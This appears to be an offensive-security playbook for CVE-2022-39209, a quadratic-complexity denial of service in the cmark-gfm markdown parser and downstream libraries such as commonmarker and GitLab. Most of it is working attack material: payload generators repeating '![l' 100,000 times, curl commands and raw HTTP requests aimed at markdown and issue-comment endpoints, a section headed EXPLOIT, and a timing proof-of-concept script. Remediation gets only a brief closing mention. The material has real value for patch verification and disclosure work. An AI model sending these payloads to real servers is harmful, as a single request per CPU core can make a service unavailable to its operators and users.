# Markdown Parser Polynomial DoS (cmark-gfm / GFM Autolink Extension)

## Overview

O(n²) algorithmic complexity in `cmark-gfm` GFM parser causes sustained CPU saturation — up to 60 seconds per request — from small crafted payload. Flaw in autolink extension's bracket-tracking loop: each `![` pushes bracket onto stack; each subsequent regular character iterates over all accumulated brackets → quadratic work. Distinct from regex ReDoS; complexity lives in `parse_inline()` bracket-tracking logic.

**CVEs:** CVE-2022-39209 (cmark-gfm), CVE-2022-2931 (GitLab), GHSA-4qw4-jpp4-8gvp (commonmarker RubyGem)
**Fixed in:** cmark-gfm >= 0.29.0.gfm.6, commonmarker >= 0.23.6, GitLab >= 15.3.2

---

## Indicators of Vulnerability

- Application accepts markdown input with server-side rendering
- `Gemfile.lock` contains `commonmarker < 0.23.6`
- `libcmark-gfm.so` version string reports `< 0.29.0.gfm.6`
- Go/Haskell/Lua/Perl/Python/R project with GFM dependency not updated since September 2022
- Response time increases with repeated `![` sequences in request body

---

## Variant 1: Direct cmark-gfm / GFM API Endpoint

### Root Cause

`autolink` extension processes input character by character in `parse_inline()`:

1. Each `![` calls `push_bracket(subject, image=true)` — appends to subject stack
2. For every subsequent regular character (e.g., `l`), autolink's `match` calls `cmark_inline_parser_in_bracket` which **iterates over all active image brackets**
3. With n `![l` repetitions: n brackets; each `l` triggers loop over all n → **O(n²) total operations**

At 100,000 repetitions, exhausts one CPU core for ~60 seconds. One request per CPU core achieves full service unavailability. Rate limiting ineffective — attacker needs only one request per available CPU.

### Exploitation Methodology

1. Identify markdown rendering endpoint
2. Confirm server-side rendering (response contains HTML, not raw markdown)
3. Generate payload and send
4. Observe response latency or timeout

### Example Requests and Responses

**Generate payload:**
```python
python3 -c 'print("![l" * 100000 + "\n")'
```

**Safe incremental test (start small):**
```bash
curl -X POST https://target.example.com/markdown \
  -H "Content-Type: application/json" \
  -d "{\"text\":\"$(python3 -c 'print(\"![l\" * 1000)')\",\"mode\":\"gfm\"}" \
  -w "\nTime: %{time_total}s\n"
```

**Full DoS payload:**
```
POST /markdown HTTP/1.1
Host: api.target.example.com
Content-Type: application/json

{
  "text": "![l![l![l![l...  (100,000 repetitions)",
  "gfm": true
}
```
```
# Expected: hangs ~60 seconds, then 502/504 or connection timeout
```

**Check auth requirement:**
```bash
curl -s -o /dev/null -w "%{http_code}" \
  -X POST https://api.target.example.com/markdown \
  -H "Content-Type: application/json" \
  -d '{"text":"test","mode":"gfm"}'
  # 200 without auth = unauthenticated endpoint
```

**Check library version:**
```bash
grep commonmarker Gemfile.lock
strings /usr/local/lib/libcmark-gfm.so | grep "gfm\."
```

---

## Variant 2: Supply Chain — Downstream Library Propagation

cmark-gfm is embedded in:
- **commonmarker** RubyGem (27M+ downloads) — wraps libcmark-gfm as native extension
- **gomarkdown** (Go)
- Haskell, Lua, Perl, Python, R cmark-gfm wrappers
- Products that vendor or statically link libcmark-gfm

### Exploitation Methodology

1. Determine whether target processes markdown
2. Identify markdown library: inspect `Gemfile.lock`, `go.mod`, `requirements.txt`, `package.json`
3. If cmark-gfm-based and version < 0.29.0.gfm.6 (or commonmarker < 0.23.6) → vulnerable
4. Locate markdown-accepting endpoint
5. Apply Variant 1 payload

### Example Requests and Responses

**Identify via dependency manifest:**
```bash
grep -r "commonmarker" Gemfile.lock
grep -r "cmark\|gomarkdown\|goldmark" go.mod go.sum
grep -ri "cmark\|markdown" requirements.txt setup.cfg pyproject.toml
```

**Probe issue tracker comment endpoint:**
```
POST /api/v4/projects/1/issues/1/notes HTTP/1.1
Host: target.example.com
Content-Type: application/json
Authorization: Bearer <token>

{
  "body": "![l![l![l![l![l... (100,000 repetitions)"
}
```
```
# Server renders markdown server-side before storing → request hangs ~60 seconds
```

**Check vendored library:**
```bash
find . -name "libcmark-gfm*" -o -name "cmark-gfm.h"
strings libcmark-gfm.so | grep -E "0\.29\.|0\.28\."
# 0.28.x or earlier → vulnerable
```

---

## Validation and Impact Demonstration

**CONFIRM**

```bash
curl -X POST https://target.example.com/markdown \
  -H "Content-Type: application/json" \
  -d '{"text":"# Hello World\n\nThis is a normal paragraph.","mode":"gfm"}' \
  -w "\nBaseline time: %{time_total}s\n"
```

**EXPLOIT**

```bash
# 1,000 repetitions — measurable slowdown
python3 -c 'import json; print(json.dumps({"text": "![l" * 1000, "mode": "gfm"}))' | \
  curl -X POST https://target.example.com/markdown \
  -H "Content-Type: application/json" -d @- \
  -w "\nTime with 1k: %{time_total}s\n"

# 100,000 repetitions — 60-second hang
python3 -c 'import json; print(json.dumps({"text": "![l" * 100000, "mode": "gfm"}))' | \
  curl -X POST https://target.example.com/markdown \
  -H "Content-Type: application/json" -d @- --max-time 70 \
  -w "\nTime with 100k: %{time_total}s\n"
```

**POC — O(n²) timing proof:**

```python
import subprocess, json, time

for n in [100, 500, 1000, 5000, 10000]:
    payload = json.dumps({"text": "![l" * n, "mode": "gfm"})
    start = time.time()
    subprocess.run(
        ["curl", "-s", "-X", "POST", "https://target.example.com/markdown",
         "-H", "Content-Type: application/json", "-d", payload],
        capture_output=True, timeout=120
    )
    elapsed = time.time() - start
    print(f"n={n:6d}: {elapsed:.2f}s")
# n×4 input → n×16 time confirms quadratic growth
```

---

## Key Takeaways

- `![l` × n produces O(n²) parser operations. ~300 KB payload (100,000 × `![l`) saturates one CPU core for 60 seconds. Rate limiting at request level does not prevent DoS.
- Supply chain propagation: cmark-gfm is reference GFM implementation embedded in Ruby, Go, Haskell, Lua, Perl, Python, R — same payload works against any unpatched downstream product.
- Key discovery questions: (1) is rendering server-side? (2) which library? (3) what version? — `Gemfile.lock`, `go.mod`, binary strings confirm exposure without triggering vulnerability.
- Remediation: upgrade commonmarker >= 0.23.6 / cmark-gfm >= 0.29.0.gfm.6; add input size limits and per-user rate limiting on markdown rendering endpoints as defence-in-depth.
